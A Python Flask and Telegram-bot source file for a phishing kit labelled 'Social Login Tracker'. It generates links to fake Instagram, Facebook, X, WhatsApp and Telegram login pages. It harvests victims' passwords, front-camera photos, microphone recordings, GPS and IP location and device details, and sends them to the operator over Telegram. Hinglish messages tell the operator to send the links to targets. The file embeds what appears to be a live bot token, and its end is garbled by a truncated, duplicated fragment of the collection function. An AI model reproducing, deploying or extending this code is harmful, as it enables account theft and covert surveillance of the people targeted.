import os, io, sqlite3, threading, time, uuid, html, base64, logging
from datetime import datetime

import requests
from flask import Flask, request, jsonify, render_template, abort
import telebot
from telebot.types import InputFile

logging.basicConfig(level=logging.INFO, format="%(asctime)s %(levelname)s %(message)s")
log = logging.getLogger("tracker")

# ---------------- config ----------------

BOT_TOKEN  = os.environ.get("9178004938:AAEs_RI6-YIU_8OtR0Cj18GXQuDWKi6tdjw", "").strip()
BASE_URL   = os.environ.get("BASE_URL", "").rstrip("/")
OWNER_ID   = int(os.environ.get("9241814391", "0") or 0)
DB         = os.environ.get("links.db", "links.db")
PING_EVERY = int(os.environ.get("PING_EVERY", "480"))

if not BOT_TOKEN:
    raise SystemExit("BOT_TOKEN env var missing")
if not BASE_URL:
    raise SystemExit("BASE_URL env var missing")

bot = telebot.TeleBot(BOT_TOKEN, parse_mode="HTML")
app = Flask(__name__)

# ---------------- db ----------------

def db():
    con = sqlite3.connect(DB, timeout=15)
    con.row_factory = sqlite3.Row
    return con

def q(sql, args=(), one=False):
    """Ek connection kholo, chalao, commit karo, band karo."""
    con = db()
    try:
        cur = con.execute(sql, args)
        rows = cur.fetchall()
        con.commit()
        return (rows[0] if rows else None) if one else rows
    finally:
        con.close()

def init_db():
    q("""CREATE TABLE IF NOT EXISTS links(
        token TEXT PRIMARY KEY, chat_id INTEGER, brand TEXT, label TEXT,
        created REAL, hits INTEGER DEFAULT 0)""")
    q("""CREATE TABLE IF NOT EXISTS hits(
        id INTEGER PRIMARY KEY AUTOINCREMENT, token TEXT, ts REAL, ip TEXT, data TEXT)""")
    try:
        q("ALTER TABLE links ADD COLUMN brand TEXT")
    except sqlite3.OperationalError:
        pass

init_db()

def esc(s):
    return html.escape(str(s if s not in (None, "") else "-"))[:300]

def owner_ok(m):
    return OWNER_ID == 0 or m.chat.id == OWNER_ID

# ---------------- pages ----------------

UI = {
 "instagram": dict(title="Instagram", logo="Instagram",
    user_ph="Phone number, username, or email", pass_ph="Password", btn="Log in",
    or_text="OR", link1="Log in with Facebook", link2="Forgot password?",
    bottom='Don\'t have an account? <b>Sign up</b>',
    redirect="https://www.instagram.com/accounts/login/"),
 "facebook": dict(title="Facebook", logo="facebook",
    user_ph="Email address or phone number", pass_ph="Password", btn="Log in",
    or_text="or", link1="Create new account", link2="Forgotten password?",
    bottom='<b>Create a Page</b> for a celebrity, brand or business.',
    redirect="https://www.facebook.com/login"),
 "x": dict(title="X. It's what's happening", logo="𝕏",
    user_ph="Phone, email, or username", pass_ph="Password", btn="Log in",
    or_text="or", link1="Sign up", link2="Forgot password?",
    bottom='', redirect="https://x.com/i/flow/login"),
 "whatsapp": dict(title="WhatsApp", logo="WhatsApp",
    user_ph="Email or phone number", pass_ph="Password", btn="Log in",
    or_text="OR", link1="Log in with Facebook", link2="Forgot password?",
    bottom='New to WhatsApp? <b>Sign up</b>',
    redirect="https://web.whatsapp.com/"),
 "telegram": dict(title="Telegram", logo="Telegram",
    user_ph="Phone number", pass_ph="Password", btn="Next",
    or_text="OR", link1="Log in with QR", link2="Forgot password?",
    bottom='<b>Sign up</b> for a new account',
    redirect="https://web.telegram.org/"),
}

def ip_geo(ip):
    if not ip:
        return None
    try:
        r = requests.get(f"http://ip-api.com/json/{ip}",
            params={"fields": "status,lat,lon,city,regionName,country,isp"}, timeout=6)
        d = r.json()
        if d.get("status") == "success":
            return {"lat": d["lat"], "lon": d["lon"], "acc": "~IP level",
                    "city": d.get("city"), "region": d.get("regionName"),
                    "country": d.get("country"), "isp": d.get("isp")}
    except Exception as e:
        log.warning("ip_geo failed: %s", e)
    return None

# ---------------- bot ----------------

@bot.message_handler(commands=["start"])
def cmd_start(m):
    if not owner_ok(m): return
    bot.reply_to(m, "<b>Social Login Tracker</b>\n\n"
        "<code>/new ig Rahul</code> — Instagram\n"
        "<code>/new fb Rahul</code> — Facebook\n"
        "<code>/new x Rahul</code> — X\n"
        "<code>/new wa Rahul</code> — WhatsApp\n"
        "<code>/new tg Rahul</code> — Telegram\n\n"
        "Login pe: front camera photo, mic clip, password, GPS + Maps, "
        "battery, device, IP.\n"
        "<code>/links</code> — list")

ALIAS = {"ig": "instagram", "insta": "instagram", "fb": "facebook",
         "tw": "x", "twitter": "x", "wa": "whatsapp", "tg": "telegram"}

@bot.message_handler(commands=["new"])
def cmd_new(m):
    if not owner_ok(m): return
    args = m.text.partition(" ")[2].split(maxsplit=1)
    brand = ALIAS.get((args[0].lower() if args else ""), "instagram")
    label = args[1].strip() if len(args) > 1 else (args[0] if args else "untitled")
    token = uuid.uuid4().hex[:16]
    q("INSERT INTO links(token, chat_id, brand, label, created) VALUES(?,?,?,?,?)",
      (token, m.chat.id, brand, label, time.time()))
    bot.reply_to(m, f"<b>{esc(label)}</b> — {brand}\n<code>{BASE_URL}/c/{token}</code>\n\n"
                    "Copy karke bhej do.")

@bot.message_handler(commands=["links"])
def cmd_links(m):
    if not owner_ok(m): return
    rows = q("SELECT * FROM links ORDER BY created DESC LIMIT 25")
    if not rows:
        return bot.reply_to(m, "Koi link nahi. /new se banao.")
    bot.reply_to(m, "\n\n".join(
        f"{esc(r['brand'])} — {esc(r['label'])} (hits {r['hits']})\n{BASE_URL}/c/{r['token']}"
        for r in rows))

# ---------------- web ----------------

@app.get("/")
def health():
    return "ok", 200

@app.get("/c/<token>")
def page(token):
    row = q("SELECT * FROM links WHERE token=?", (token,), one=True)
    if not row: abort(404)
    brand = request.args.get("b", row["brand"])
    if brand not in UI: brand = "instagram"
    redirect = request.args.get("r", "1") != "0"
    return render_template("t.html", token=token, brand=brand,
                           ui=UI[brand], redirect=("1" if redirect else "0"))

def build_caption(row, creds, info, ip, geo):
    L = [f"<b>🔴 {esc(row['brand'].upper())} LOGIN</b> — {esc(row['label'])}",
         f"<b>Time:</b> {datetime.now():%d-%b-%Y %H:%M:%S}", "",
         f"<b>User:</b> <code>{esc(creds.get('user'))}</code>",
         f"<b>Pass:</b> <code>{esc(creds.get('pass'))}</code>", ""]

    if geo:
        L.append(f"<b>Location:</b> {geo['lat']:.6f}, {geo['lon']:.6f} (±{esc(geo.get('acc'))})\n"
                 f"<a href=\"https://www.google.com/maps?q={geo['lat']},{geo['lon']}\">▶ Google Maps</a>")
        if geo.get("city"):
            L.append(f"<b>Area:</b> {esc(geo.get('city'))}, {esc(geo.get('region'))}, {esc(geo.get('country'))}")
        if geo.get("isp"):
            L.append(f"<b>ISP:</b> {esc(geo.get('isp'))}")
    else:
        L.append("<b>Location:</b> denied")

    b = info.get("battery")
    if isinstance(b, dict):
        L.append(f"<b>Battery:</b> {esc(b.get('level'))}% {'⚡ charging' if b.get('charging') else '🔋'}")
    else:
        L.append(f"<b>Battery:</b> {esc(b or 'unknown')}")

    L += ["",
        f"<b>Device:</b> {esc(info.get('uaModel') or info.get('platform'))}",
        f"<b>Platform:</b> {esc(info.get('platform'))} {esc(info.get('uaPlatformVersion') or '')}",
        f"<b>Screen:</b> {esc(info.get('screen'))} | {esc(info.get('viewport'))} | DPR {esc(info.get('dpr'))}",
        f"<b>Cores:</b> {esc(info.get('cores'))} | <b>RAM:</b> {esc(info.get('memoryGB'))}GB | <b>Touch:</b> {esc(info.get('touch'))}",
        f"<b>Lang:</b> {esc(info.get('language'))} | <b>TZ:</b> {esc(info.get('timezone'))}",
        f"<b>IP:</b> <code>{esc(ip)}</code>",
        f"<b>Ref:</b> {esc(info.get('referrer'))}",
        f"<b>Token:</b> <code>{esc(row['token'])}</code>", "",
        f"<b>UA:</b> <code>{esc(info.get('userAgent'))}</code>"]
    return "\n".join(L)[:1020]

@app.post("/collect")
def collect():
    p = request.get_json(force=True, silent=True) or {}
    token = p.get("token")

    row = q("SELECT * FROM links WHERE token=?", (token,), one=True)
    if not row:
        return jsonify(ok=False), 404
    q("UPDATE links SET hits = hits + 1 WHERE token=?", (token,))

    creds = p.get("creds") or {}
    info  = p.get("info") or {}
    ip = (request.headers.get("X-Forwarded-For", request.remote_addr) or "").split(",")[0].strip()

    geo = p.get("geo") or ip_geo(ip)
    if geo:
        geo = dict(geo)
        geo["acc"] = geo.get("acc") or "GPS"

    caption = build_caption(row, creds, info, ip, geo)

    q("INSERT INTO hits(token, ts, ip, data) VALUES(?,?,?,?)",
      (token, time.time(), ip, str(p)[:4000]))

    chat_id = row["chat_id"]
    ph = p.get("photo")
    au = p.get("audio")

    raw = None
    if ph and "," in ph:
        try:
            raw = base64.b64decode(ph.split(",", 1)[1])
        except Exception as e:
            log.warning("photo decode failed: %s", e)

    sent = False
    if raw:
        try:
            bot.send_photo(chat_id, InputFile(io.BytesIO(raw), "cam.jpg"),
                           caption=caption, parse_mode="HTML", timeout=60)
            sent = True
        except Exception as e:
            log.warning("photo send failed: %s", e)

    if not sent:
        try:
            bot.send_message(chat_id, caption, parse_mode="HTML")
        except Exception as e:
            log.warning("message send failed: %s", e)

    if au and isinstance(au, dict) and au.get("data"):
        try:
            ad = au["data"]
            if "," in ad:
                ad = ad.split(",", 1)[1]
            ab = base64.b64decode(ad)
            if len(ab) > 1200:
                f = io.BytesIO(ab)
                f.name = "mic.webm"
                bot.send_audio(chat_id, InputFile(f, "mic.webm"),
                               title="Microphone", performer=row["label"], timeout=120)
        except Exception as e:
            log.warning("audio send failed: %s", e)

    return jsonify(ok=True), 200

# ---------------- runner ----------------

def poll_loop():
    while True:
        try:
            bot.infinity_polling(timeout=30, long_polling_timeout=25, none_stop=True)
        except Exception as e:
            log.warning("polling crashed: %s", e)
            time.sleep(5)

def keep_alive():
    while True:
        time.sleep(PING_EVERY)
        try:
            requests.get(f"{BASE_URL}/", timeout=10)
        except Exception:
            pass

if __name__ == "__main__":
    threading.Thread(target=poll_loop, daemon=True).start()
    threading.Thread(target=keep_alive, daemon=True).start()
    app.run(host="0.0.0.0", port=int(os.environ.get("PORT", "10000")), threaded=True)p()
    geo = p.get("geo") or ip_geo(ip)
    if geo:
        geo = dict(geo); geo["acc"] = geo.get("acc") or "GPS"

    caption = build_caption(row, creds, info, ip, geo)
    with db() as con:
        con.execute("INSERT INTO hits(token,ts,ip,data) VALUES(?,?,?,?)",
                    (token, time.time(), ip, str(p)[:4000]))

    chat_id = row["chat_id"]
    ph, au = p.get("photo"), p.get("audio")

    try:
        raw = base64.b64decode(ph.split(",", 1)[1]) if ph and "," in ph else None
        if raw:
            bot.send_photo(chat_id, InputFile(io.BytesIO(raw), "cam.jpg"),
                           caption=caption, parse_mode="HTML", timeout=60)
